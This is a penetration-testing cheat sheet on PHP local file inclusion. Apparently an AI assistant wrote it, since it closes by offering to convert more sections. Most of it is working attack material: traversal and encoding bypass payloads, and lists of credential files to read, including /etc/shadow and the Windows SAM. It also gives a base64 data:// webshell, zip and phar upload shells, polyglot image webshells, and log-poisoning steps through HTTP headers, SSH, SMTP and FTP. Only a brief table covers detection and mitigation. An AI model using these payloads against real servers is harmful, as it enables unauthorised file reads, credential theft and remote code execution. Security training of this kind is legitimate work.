# File Inclusion — LFI / RFI

> [!TLDR]
> **WHEN:** Application dynamically includes files based on user input (`?page=`, `?file=`, `?lang=`, `?include=`).
>
> **FLOW:** IDENTIFY PARAM → TEST TRAVERSAL → BYPASS FILTERS → LEVERAGE WRAPPERS / LOG POISONING → RCE
>
> **PRIMARY CHECKS:** `../` → `....//` → `%2e%2e%2f` → `php://filter` → log locations → `ffuf`
>
> **GOAL:** Read sensitive files (`/etc/passwd`, source code, configs) or achieve Remote Code Execution via log poisoning, wrappers, or file upload combinations.

---

## 🎯 OBJECTIVE

Exploit dynamic file inclusion to read sensitive files from the server filesystem (credentials, source code, configuration) or escalate to Remote Code Execution by poisoning logs, abusing PHP wrappers, or combining LFI with a file upload vulnerability.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Step 1: Discover hidden LFI-capable parameters
ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt:FUZZ \
     -u "http://target.com/index.php?FUZZ=test" \
     -mc 200 -fs <baseline_size>

# Step 2: Fuzz known parameter with LFI payloads
ffuf -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt:FUZZ \
     -u "http://target.com/index.php?lang=FUZZ" \
     -mc 200 -fs <baseline_size>
```

## Manual

### Parameter Identification

```text
# Look for file-related parameters in URLs, forms, and hidden fields
?file=
?path=
?page=
?include=
?inc=
?template=
?lang=
?language=
?dir=
?document=
?root=
?folder=
```

### Vulnerable Functions (Source Code Review)

| Language | Vulnerable Functions |
|---|---|
| **PHP** | `include()`, `require()`, `include_once()`, `require_once()`, `file_get_contents()`, `fopen()`, `readfile()` |
| **Node.js** | `fs.readFile()`, `fs.readFileSync()` |
| **Python** | `open()`, `file()` |
| **Java** | `FileInputStream`, `Files.readAllLines()` |
| **.NET** | `File.ReadAllText()`, `StreamReader` |

### Basic LFI Test

```bash
# Test with common readable files
curl "http://target.com/index.php?file=../../../../etc/passwd"
curl "http://target.com/index.php?file=../../../../windows/win.ini"

# Verify output contains expected content
curl -s "URL" | grep -q "root:" && echo "LFI CONFIRMED"
```

> [!CHECK]  
> **Interesting observations:**
> - Page content changes based on parameter value
> - Error messages reveal full file paths or web root
> - Response size differs when including valid vs invalid files
> - File extension is appended automatically (`.php`, `.txt`)

---

# 🧭 02 — DECISION TREE

```text
                     LFI PARAMETER FOUND
                          │
                          ▼
                 Test basic traversal
                 (../../../../etc/passwd)
                          │
                          ▼
                 File included?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Need source    Filter bypass needed
              code?               │
                    │             ▼
                   YES      ┌─────┴──────┐
                    │       ▼            ▼
                    ▼   Non-recursive   Extension
              php://filter   filter?    appended?
              (base64)        │            │
                    │        YES          YES
                    ▼         │            │
              Decode output   ▼            ▼
                    │    ....//         %00 (PHP<5.3)
                    ▼    %2e%2e%2f      /././ (PHP<5.5)
              Read files                │
                    │                   │
                    ▼                   ▼
              Need RCE?           Test bypass
                    │                   │
                    ▼                   ▼
              ┌─────┼──────┐      Still blocked?
              ▼     ▼      ▼            │
          Log     File    PHP           ▼
          Poison  Upload  Wrappers   Try double
              │     │      │        URL encoding
              ▼     ▼      ▼           │
           RCE   RCE    RCE            ▼
                                   Move to next
                                   attack vector
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Basic Path Traversal

> [!WHEN]  
> Application includes files without proper sanitization.

### CHECK

```bash
# Test different traversal depths
curl "http://target.com/index.php?file=../etc/passwd"
curl "http://target.com/index.php?file=../../../../etc/passwd"
curl "http://target.com/index.php?file=../../../../../../etc/passwd"
```

### EXPLOIT (Linux Targets)

```text
/etc/passwd
/etc/shadow
/etc/hosts
/etc/hostname
/proc/version
/proc/self/environ
/proc/self/cmdline
/var/log/apache2/access.log
/var/log/nginx/access.log
/var/log/auth.log
/var/lib/php/sessions/sess_<PHPSESSID>
/var/www/html/config.php
/var/www/html/wp-config.php
```

### EXPLOIT (Windows Targets)

```text
C:\Windows\win.ini
C:\Windows\System32\drivers\etc\hosts
C:\Windows\System32\config\SAM
C:\Windows\System32\config\SYSTEM
C:\inetpub\wwwroot\web.config
C:\xampp\htdocs\config.php
C:\Users\Administrator\Desktop\flag.txt
```

### VERIFY

```bash
curl -s "URL" | grep -q "root:" && echo "SUCCESS"
```

### NEXT

```text
File read works?
 ├── YES → Extract sensitive data → Move to next target
 └── NO  → Check filters / try bypasses
```

---

## Attack Vector 2 — Filter Bypasses

> [!WHEN]  
> Basic `../` is blocked or stripped by the application.

### CHECK

```bash
# Test if filter is recursive or non-recursive
curl "http://target.com/index.php?file=....//....//etc/passwd"
```

### EXPLOIT — Non-Recursive Filter Bypass

```text
# If str_replace("../", "") is used, double the pattern
....//....//....//etc/passwd
..../..../..../etc/passwd
....\/....\/....\/etc/passwd
```

### EXPLOIT — URL Encoding

```text
# Single URL encoding
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
..%2f..%2f..%2fetc%2fpasswd

# Double URL encoding (if decoded twice by app)
%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd
```

### EXPLOIT — Null Byte Injection (PHP < 5.3.4)

```text
# Bypasses appended extensions like .php
/etc/passwd%00
/etc/passwd%00.jpg
```

### EXPLOIT — Path Truncation (PHP < 5.5)

```text
# Generate long path to trigger filesystem truncation
/etc/passwd/././././././././././.[repeat ~2048 chars]

# Generate with Python
python3 -c "print('../../../../etc/passwd' + '/.' * 1000)"
```

### VERIFY

```bash
curl -s "URL" | grep -q "root:" && echo "BYPASS SUCCESS"
```

### NEXT

```text
Bypass worked?
 ├── YES → Continue exploitation
 └── NO  → Try next bypass or move to wrappers
```

---

## Attack Vector 3 — PHP Wrappers

> [!WHEN]  
> You need to read PHP source code (which normally executes instead of displaying), or need RCE without log poisoning.

### CHECK

```bash
# Test if PHP filters are supported
curl "http://target.com/index.php?file=php://filter/convert.base64-encode/resource=index"
```

### EXPLOIT — Source Code Disclosure

```text
# Read PHP source as base64 (prevents execution)
php://filter/convert.base64-encode/resource=index.php
php://filter/convert.base64-encode/resource=config
php://filter/convert.base64-encode/resource=wp-config.php
php://filter/convert.base64-encode/resource=database.php
php://filter/convert.base64-encode/resource=includes/config.inc.php
```

### Decode Output

```bash
# Clean extraction via CLI
curl -s "URL" | grep -o '[A-Za-z0-9+/=]*' | tr -d '\n' | base64 -d

# Or save and decode
curl -s "URL" > encoded.txt
cat encoded.txt | base64 -d > source.php
grep -i "password\|secret\|key\|token" source.php
```

### EXPLOIT — RCE via data:// Wrapper

```text
# Requires allow_url_include=On
# Base64 of: <?php system($_GET['cmd']); ?>
data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+

# Usage:
?file=data://text/plain;base64,PD9waH...&cmd=id
```

### EXPLOIT — RCE via zip:// Wrapper (Requires File Upload)

```text
# 1. Create shell.php, zip it, rename to .jpg
echo '<?php system($_GET["cmd"]); ?>' > shell.php
zip shell.zip shell.php
mv shell.zip shell.jpg

# 2. Upload shell.jpg

# 3. Include via zip wrapper
?file=zip://path/to/uploads/shell.jpg%23shell.php&cmd=id
```

### EXPLOIT — RCE via phar:// Wrapper (Requires File Upload)

```text
# Create PHAR archive with embedded PHP
# Upload as disguised image, then include:
?file=phar://uploads/shell.jpg/shell.txt&cmd=id
```

### VERIFY

```bash
curl "URL&cmd=id" | grep -q "uid=" && echo "RCE CONFIRMED"
```

### NEXT

```text
Source code extracted?
 ├── YES → Analyze for credentials / logic flaws
 └── NO  → Check allow_url_include / try log poisoning
```

---

## Attack Vector 4 — Log Poisoning

> [!WHEN]  
> You can control data written to a log file that is accessible via LFI.

### CHECK

```bash
# Identify log location and test inclusion
curl "http://target.com/index.php?file=../../../../var/log/apache2/access.log"
```

### EXPLOIT — PHP Session Poisoning (Most Reliable)

```bash
# Step 1: Get PHPSESSID from cookies
curl -I http://target.com/ | grep -i set-cookie

# Step 2: Poison session via LFI parameter
curl "http://target.com/index.php?lang=<?php system(\$_GET['cmd']); ?>"

# Step 3: Include poisoned session
curl "http://target.com/index.php?file=../../../../var/lib/php/sessions/sess_<PHPSESSID>&cmd=id"
```

> [!TIP]  
> Also check `/tmp/sess_<PHPSESSID>` if `/var/lib/php/sessions/` fails.

### EXPLOIT — Apache/Nginx Access Log Poisoning

```bash
# Step 1: Poison User-Agent header
curl -H "User-Agent: <?php system(\$_GET['cmd']); ?>" http://target.com/

# Step 2: Include poisoned log
curl "http://target.com/index.php?file=../../../../var/log/apache2/access.log&cmd=id"
```

> [!CHECK]  
> Alternative log locations:
> - `/var/log/httpd/access_log`
> - `/var/log/nginx/access.log`

### EXPLOIT — SSH Auth Log Poisoning

```bash
# Step 1: Poison username in SSH attempt
ssh '<?php system($_GET["cmd"]); ?>'@target.com

# Step 2: Include auth log
curl "http://target.com/index.php?file=../../../../var/log/auth.log&cmd=id"
```

> [!CHECK]  
> Alternative: `/var/log/secure` (CentOS/RHEL)

### EXPLOIT — Mail / FTP Log Poisoning

```bash
# Mail: Poison sender field via SMTP
telnet target.com 25
MAIL FROM: <?php system($_GET["cmd"]); ?>

# Include mail log
?file=../../../../var/log/mail.log&cmd=id

# FTP: Poison username
ftp target.com
# Username: <?php system($_GET["cmd"]); ?>

# Include FTP log
?file=../../../../var/log/vsftpd.log&cmd=id
```

### VERIFY

```bash
curl "URL&cmd=id" | grep -q "uid=" && echo "LOG POISONING RCE CONFIRMED"
```

### NEXT

```text
RCE achieved?
 ├── YES → Upgrade to reverse shell → Pivot
 └── NO  → Try alternate log location or file upload
```

---

## Attack Vector 5 — File Upload + LFI

> [!WHEN]  
> Application has both a file upload form and an LFI vulnerability, but wrappers are disabled.

### CHECK

```bash
# Identify upload directory via source disclosure or brute force
ffuf -w directories.txt:FUZZ \
     -u "http://target.com/index.php?file=FUZZ/shell.gif" \
     -mc 200
```

### EXPLOIT — Malicious Image Upload

```bash
# Step 1: Create malicious image with embedded PHP
echo 'GIF89a<?php system($_GET["cmd"]); ?>' > shell.gif
# Or for JPEG:
echo -e '\xFF\xD8\xFF\xE0<?php system($_GET["cmd"]); ?>' > shell.jpg

# Step 2: Upload via web interface

# Step 3: Include via LFI
curl "http://target.com/index.php?file=../../../../var/www/uploads/shell.gif&cmd=id"
```

### VERIFY

```bash
curl "URL&cmd=id" | grep -q "uid=" && echo "UPLOAD+LFI RCE CONFIRMED"
```

### NEXT

```text
Upload directory found?
 ├── YES → Upload malicious file → Include via LFI
 └── NO  → Use ffuf or source disclosure to locate it
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
# Verify file read
curl -s "URL" | grep -q "root:" && echo "LFI WORKS"

# Verify RCE
curl "URL&cmd=id" | grep -q "uid=" && echo "RCE CONFIRMED"

# Verify source code disclosure
curl -s "URL" | base64 -d | grep -i "<?php"
```

> [!SUCCESS]  
> Confirm the actual behavior matches expectations before moving to next steps.


>[!NOTE] use this if normal php command breaks log 
```
<?php if(isset($_GET['cx'])) { system($_GET['cx']); } ?>

```
---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Log poisoning is persistent and difficult to clean. File uploads can be removed.

### Action

```bash
# Remove uploaded malicious files
rm /var/www/uploads/shell.gif

# Note: Log poisoning cannot be easily cleaned
# Document poisoned logs for the report
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
FILE INCLUSION
│
├── Identify parameter (?file, ?page, ?lang)
├── Test basic traversal (../../../../etc/passwd)
│      └── YES → Read files / Need source? → php://filter
│      └── NO  → Bypass filters
│
├── Filter bypass
│      ├── Non-recursive → ....//
│      ├── URL encoded → %2e%2e%2f
│      ├── Double encoded → %252e%252e%252f
│      ├── Null byte → %00 (PHP<5.3)
│      └── Truncation → /././ (PHP<5.5)
│
├── Need source code?
│      └── php://filter/convert.base64-encode/resource=
│
├── Need RCE?
│      ├── Log poisoning (Session/Apache/SSH/Mail/FTP)
│      ├── PHP wrappers (data://, zip://, phar://)
│      └── File upload + LFI combination
│
└── Automation
       ├── ffuf parameter discovery
       └── ffuf payload fuzzing
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Basic LFI|`?file=../../../../etc/passwd`|
|Non-recursive bypass|`?file=....//....//....//etc/passwd`|
|URL encoded|`?file=%2e%2e%2f%2e%2e%2fetc%2fpasswd`|
|Double URL encoded|`?file=%252e%252e%252f%252e%252e%252fetc%252fpasswd`|
|Null byte (PHP<5.3)|`?file=../../../../etc/passwd%00`|
|Path truncation (PHP<5.5)|`?file=../../../../etc/passwd/./././.[x2000]`|
|Source disclosure|`?file=php://filter/convert.base64-encode/resource=index`|
|RCE via data://|`?file=data://text/plain;base64,<base64_payload>&cmd=id`|
|RCE via zip://|`?file=zip://uploads/shell.jpg%23shell.php&cmd=id`|
|RCE via phar://|`?file=phar://uploads/shell.jpg/shell.txt&cmd=id`|
|Session poison|`?lang=<?php system(\$_GET['cmd']); ?>` then include session|
|Apache log poison|`curl -H "User-Agent: <?php system(\$_GET['cmd']); ?>" URL`|
|SSH log poison|`ssh '<?php system($_GET["cmd"]); ?>'@target`|
|Decode base64 output|`curl -s URL \| grep -o '[A-Za-z0-9+/=]*' \| base64 -d`|
|Discover parameters|`ffuf -w params.txt:FUZZ -u "URL?FUZZ=test" -mc 200`|
|Fuzz LFI payloads|`ffuf -w LFI-Jhaddix.txt:FUZZ -u "URL?lang=FUZZ" -mc 200`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Basic LFI|WAF rules for `../`|Use allowlist of permitted files; avoid dynamic includes|
|Filter bypass|Encoded traversal sequences|Normalize input before validation; use realpath()|
|PHP wrapper abuse|`php://` in request parameters|Disable `allow_url_include`; block `php://` in input|
|Log poisoning|PHP code in log entries|Sanitize logged data; restrict log file permissions|
|File upload + LFI|Malicious file signatures|Validate file content (not just extension); store uploads outside webroot|
|Parameter fuzzing|High volume of 404s|Rate limiting; custom error pages|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **LFI is not just "reading files."** It is a gateway to source code disclosure (via `php://filter`), credential harvesting (via config files), and ultimately RCE (via log poisoning or wrappers). Always test wrappers first — they are faster and more reliable than log poisoning. When log poisoning is necessary, **PHP session poisoning is the most reliable** because you control the exact content and location.

> [!TLDR]  
> **1. Find parameter → 2. Test `../` → 3. Bypass filters if blocked → 4. Use `php://filter` for source code → 5. Use log poisoning or wrappers for RCE → 6. Verify → 7. Cleanup.**

---

This completes the **File Inclusion (LFI/RFI)** field manual entry in the Icarus template format.

Would you like me to convert another section (e.g., **SQL Injection**, **XXE**, **SSTI**, or **Command Injection**) into this same operational format?